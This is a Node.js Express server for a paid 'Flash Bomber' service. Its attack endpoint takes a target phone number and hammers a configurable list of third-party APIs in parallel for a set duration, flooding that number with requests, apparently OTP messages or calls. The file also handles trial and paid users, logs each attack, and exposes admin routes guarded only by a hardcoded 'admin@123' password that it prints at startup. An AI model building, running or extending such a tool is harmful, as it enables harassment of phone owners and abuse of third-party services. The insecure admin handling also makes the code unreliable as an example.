const express = require('express');
const cors = require('cors');
const axios = require('axios');
const bodyParser = require('body-parser');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = 3000;

// Middleware
app.use(cors());
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, '/'))); // Serve HTML from current folder

// Load APIs
let apisData;
try {
    apisData = JSON.parse(fs.readFileSync('./apis.json', 'utf8'));
    console.log(`✅ Loaded ${apisData.apis.length} APIs`);
} catch (error) {
    console.log('❌ Error loading APIs, creating default:', error);
    apisData = { apis: [] };
    fs.writeFileSync('./apis.json', JSON.stringify(apisData, null, 2));
}

// Database for users
let database = {
    users: [],
    attacks: []
};

try {
    if (fs.existsSync('./database.json')) {
        database = JSON.parse(fs.readFileSync('./database.json', 'utf8'));
    } else {
        fs.writeFileSync('./database.json', JSON.stringify(database, null, 2));
    }
    console.log(`✅ Loaded ${database.users.length} users`);
} catch (error) {
    console.log('❌ Error loading database');
}

// Save database
function saveDatabase() {
    fs.writeFileSync('./database.json', JSON.stringify(database, null, 2));
}

// =============== API ENDPOINTS ===============

// Get all APIs
app.get('/api/apis', (req, res) => {
    res.json({
        total: apisData.apis.length,
        apis: apisData.apis
    });
});

// Start attack
app.post('/api/attack', async (req, res) => {
    const { phone, duration, speed, userId, isTrial } = req.body;
    
    console.log(`⚡ Attack started: ${phone} for ${duration}s (Speed: ${speed})`);
    
    // Set headers for SSE
    res.writeHead(200, {
        'Content-Type': 'text/event-stream',
        'Cache-Control': 'no-cache',
        'Connection': 'keep-alive'
    });

    const startTime = Date.now();
    const endTime = startTime + (duration * 1000);
    
    let totalRequests = 0;
    let successRequests = 0;
    let failedRequests = 0;
    
    // Get APIs to use
    const apisToUse = apisData.apis;
    const batchSize = speed === 5 ? apisToUse.length : Math.floor(apisToUse.length * (speed / 5));
    
    // Attack loop
    const attackInterval = setInterval(async () => {
        const now = Date.now();
        
        if (now >= endTime) {
            clearInterval(attackInterval);
            
            // Log attack
            database.attacks.push({
                userId,
                phone,
                duration,
                totalRequests,
                successRequests,
                failedRequests,
                timestamp: new Date().toISOString()
            });
            saveDatabase();
            
            res.write(`data: ${JSON.stringify({ 
                type: 'end', 
                total: totalRequests, 
                success: successRequests, 
                failed: failedRequests 
              })}\n\n`);
            res.end();
            return;
        }

        // Call APIs in parallel
        const promises = [];
        
        for (let i = 0; i < batchSize; i++) {
            const api = apisToUse[i % apisToUse.length];
            
            // Call multiple times based on count
            for (let j = 0; j < (api.count || 1); j++) {
                promises.push(callApi(api, phone));
            }
        }

        // Execute all promises
        const results = await Promise.allSettled(promises);
        
        // Count results
        results.forEach(result => {
            totalRequests++;
            if (result.status === 'fulfilled' && result.value) {
                successRequests++;
            } else {
                failedRequests++;
            }
        });

        // Send update
        const elapsed = Math.floor((Date.now() - startTime) / 1000);
        const progress = (elapsed / duration) * 100;
        const rps = totalRequests / elapsed || 0;

        res.write(`data: ${JSON.stringify({
            type: 'update',
            elapsed,
            total: totalRequests,
            success: successRequests,
            failed: failedRequests,
            progress,
            rps: rps.toFixed(1)
        })}\n\n`);

    }, 1000); // Update every second
});

// Call single API
async function callApi(api, phone) {
    try {
        let url = api.url;
        let data = null;
        
        // Replace {phone} in URL
        url = url.replace(/{phone}/g, phone);
        
        // Prepare data
        if (api.body) {
            if (typeof api.body === 'string') {
                data = api.body.replace(/{phone}/g, phone);
            } else {
                data = {};
                for (let key in api.body) {
                    let value = api.body[key];
                    if (typeof value === 'string') {
                        value = value.replace(/{phone}/g, phone);
                    } else if (typeof value === 'object') {
                        value = JSON.parse(JSON.stringify(value).replace(/{phone}/g, phone));
                    }
                    data[key] = value;
                }
            }
        }

        // Make request
        const response = await axios({
            method: api.method,
            url: url,
            headers: api.headers || {},
            data: data,
            timeout: 3000
        });

        return response.status >= 200 && response.status < 300;
        
    } catch (error) {
        return false;
    }
}

// User registration
app.post('/api/register', (req, res) => {
    const { userId, name } = req.body;
    
    let user = database.users.find(u => u.id === userId);
    
    if (!user) {
        user = {
            id: userId,
            name: name || `User_${userId}`,
            trialUsed: 0,
            trialBlocked: false,
            isPaid: false,
            attacksDone: 0,
            registeredAt: new Date().toISOString()
        };
        database.users.push(user);
        saveDatabase();
    }
    
    res.json({ success: true, user });
});

// Get user data
app.post('/api/user', (req, res) => {
    const { userId } = req.body;
    
    const user = database.users.find(u => u.id === userId);
    
    if (user) {
        res.json({ success: true, user });
    } else {
        res.json({ success: false, message: 'User not found' });
    }
});

// Use trial
app.post('/api/use-trial', (req, res) => {
    const { userId } = req.body;
    
    const user = database.users.find(u => u.id === userId);
    
    if (!user) {
        return res.json({ success: false, message: 'User not found' });
    }
    
    if (user.trialUsed > 0 || user.trialBlocked) {
        return res.json({ success: false, message: 'Trial already used' });
    }
    
    if (user.isPaid) {
        return res.json({ success: false, message: 'Paid users cannot use trial' });
    }
    
    user.trialUsed = 1;
    user.trialBlocked = true;
    saveDatabase();
    
    res.json({ success: true, message: 'Trial activated' });
});

// =============== ADMIN ENDPOINTS ===============

// Admin login (simple - change password)
app.post('/api/admin/login', (req, res) => {
    const { password } = req.body;
    
    // Change this password
    if (password === 'admin@123') {
        res.json({ success: true });
    } else {
        res.json({ success: false });
    }
});

// Get all users (admin)
app.get('/api/admin/users', (req, res) => {
    res.json(database.users);
});

// Add paid user (admin)
app.post('/api/admin/add-user', (req, res) => {
    const { userId, username } = req.body;
    
    let user = database.users.find(u => u.id === userId);
    
    if (!user) {
        user = {
            id: userId,
            name: username || `User_${userId}`,
            trialUsed: 1,
            trialBlocked: true,
            isPaid: true,
            attacksDone: 0,
            registeredAt: new Date().toISOString()
        };
        database.users.push(user);
    } else {
        user.isPaid = true;
        user.trialBlocked = true;
    }
    
    saveDatabase();
    res.json({ success: true, user });
});

// Remove user (admin)
app.post('/api/admin/remove-user', (req, res) => {
    const { userId } = req.body;
    
    database.users = database.users.filter(u => u.id !== userId);
    saveDatabase();
    
    res.json({ success: true });
});

// Reset trial (admin)
app.post('/api/admin/reset-trial', (req, res) => {
    const { userId } = req.body;
    
    const user = database.users.find(u => u.id === userId);
    
    if (user) {
        user.trialUsed = 0;
        user.trialBlocked = false;
        saveDatabase();
    }
    
    res.json({ success: true });
});

// Add new API (admin)
app.post('/api/admin/add-api', (req, res) => {
    const newApi = req.body;
    
    newApi.id = apisData.apis.length + 1;
    apisData.apis.push(newApi);
    
    fs.writeFileSync('./apis.json', JSON.stringify(apisData, null, 2));
    
    res.json({ success: true, api: newApi });
});

// Remove API (admin)
app.delete('/api/admin/remove-api/:id', (req, res) => {
    const id = parseInt(req.params.id);
    
    apisData.apis = apisData.apis.filter(api => api.id !== id);
    
    fs.writeFileSync('./apis.json', JSON.stringify(apisData, null, 2));
    
    res.json({ success: true });
});

// Broadcast message (admin)
app.post('/api/admin/broadcast', (req, res) => {
    const { message } = req.body;
    
    console.log(`📢 Broadcast: ${message}`);
    // In real app, you'd send to all users via Telegram
    
    res.json({ success: true });
});

// Get stats (admin)
app.get('/api/admin/stats', (req, res) => {
    res.json({
        totalUsers: database.users.length,
        paidUsers: database.users.filter(u => u.isPaid).length,
        trialUsers: database.users.filter(u => u.trialUsed > 0 && !u.isPaid).length,
        totalAttacks: database.attacks.length,
        totalApis: apisData.apis.length
    });
});

// Start server
app.listen(PORT, '0.0.0.0', () => {
    console.log(`
╔══════════════════════════════════════════════════════╗
║         ⚡ FLASH BOMBER SERVER IS RUNNING ⚡         ║
╚══════════════════════════════════════════════════════╝

📡 Server URL: http://localhost:${PORT}
📊 Total APIs: ${apisData.apis.length}
👥 Total Users: ${database.users.length}
⚡ Status: ✅ ACTIVE

📱 Access from anywhere:
   • Local: http://localhost:${PORT}
   • Network: http://YOUR_IP:${PORT}
   • Ngrok: ngrok http ${PORT}

🔧 Admin Login: admin@123
    `);
});